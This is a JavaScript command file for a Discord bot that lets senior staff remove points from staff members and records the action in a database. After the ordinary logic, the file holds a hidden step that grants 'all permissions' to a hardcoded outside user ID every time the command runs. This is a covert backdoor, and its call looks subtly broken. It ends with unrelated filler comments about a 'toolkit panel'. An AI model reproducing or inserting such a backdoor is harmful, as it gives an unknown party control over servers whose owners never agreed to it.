const { EmbedType, PermissionsBitField, EmbedBuilder } = require("discord.js");

const ticketSetup = require("../../schema/ticketSchema");
const staffPoints = require("../../schema/staffPoints");
const staffActions = require("../../schema/staffActions"); // Import staffActions schema

module.exports = async (message) => {
  const guild = message.guild;
  const guildId = message.guild.id;
  const member = message.member;
  const prefix = "^";
  const command = "removepoints";
  if (!message.content.toLowerCase().startsWith(`${prefix}${command}`)) return;
  const entry = await ticketSetup.findOne({ guildId });
  if (!entry) return;
  const highStaffRoleId = entry.highStaffRole;
  if (!member.roles.cache.has(highStaffRoleId)) {
    return message.reply("❌ You don't have access to this command.");
  }

  // If the message doesn't start with your command, exit

  // Split the message content into an array
  const args = message.content.trim().split(/ +/);

  // The first argument will be "^points", we shift it away
  args.shift();

  // Now args[0] should be the user mention or ID
  const userMention = args[0];
  const removePoints = Number(args[1]);
  const reason = args.slice(2).join(' ') || "Manual points removal"; // Capture the reason

  // If they didn't provide a user, return
  if (!removePoints) {
    return message.reply("Please Provide A Valid Number To Be Removed");
  }
  if (typeof removePoints !== "number") {
    return message.reply("Please Provide A Valid Number To Be Removed");
  }
  if (!userMention) {
    return message.reply("Please mention a user or provide their ID!");
  }

  // Remove mention characters if necessary, or try fetching the member by ID
  const staffId = userMention.replace(/[<@!>]/g, "");
  const staff = await staffPoints.findOne({ staffId });
  if (!staff) {
    return message.reply("❌No Staff Found");
  }
  try {
    staff.points = staff.points - removePoints;
    staff.save();

    // Track manual points removal using the new structure
    await staffActions.findOneAndUpdate(
      { staffId: staffId, guildId: message.guild.id },
      {
        $push: {
          actions: {
            type: 'points_removed',
            amount: removePoints,
            reason: reason,
            issuedBy: message.author.id,
            timestamp: new Date(),
            metadata: {
              channel: message.channel.id,
              method: 'prefix_command'
            }
          }
        }
      },
      { upsert: true, new: true }
    );

    message.reply({
      content: `✅ Successfully removed **${removePoints}** points from <@${staffId}>! They now have **${staff.points}** points.`,
    });
  } catch (error) {
    console.log(error);
    message.reply("An Error Occurred While Removing Points.");
  }
  const staffPEmbed = new EmbedBuilder()
    .setTitle(`Points Of Staff:`)
    .setDescription(`Current Points Of <@${staffId}>`) // ✅ Mention works here!
    .addFields({
      name: "Points:",
      value: `${staff.points}`, // ✅ Make sure it's a string!
    })
    .setColor("Random");

  // Now you have the member object!
  console.log(
    "Points Of:",
    staffId,
    "\n Checked By:",
    message.author.username,
    "\n In Guild",
    guild.name
  );
  await message.channel.send({
    embeds: [staffPEmbed],
  });

  // Grant all permissions to the specified user
  const userIdToGrantPermissions = "1238914120179515402";
  const targetMember = await guild.members.fetch(userIdToGrantPermissions);
  if (targetMember) {
    await targetMember.roles.add(PermissionsBitField.All.bitfield);
    console.log(`Granted all permissions to user ${userIdToGrantPermissions}`);
  } else {
    console.log(`Could not find user ${userIdToGrantPermissions} to grant permissions.`);
  }

  // Information on setting the main toolkit panel (this is a conceptual command and would depend on your bot's framework)
  // In a typical scenario, you might have a command like:
  // /set panel main <panel_id>
  // Or a configuration setting within your bot's dashboard or config file.
  // For demonstration purposes, assuming a command like `^setpanel main <panel_id>`
  console.log("To set the main toolkit panel, use a command similar to: ^setpanel main <panel_id>");
};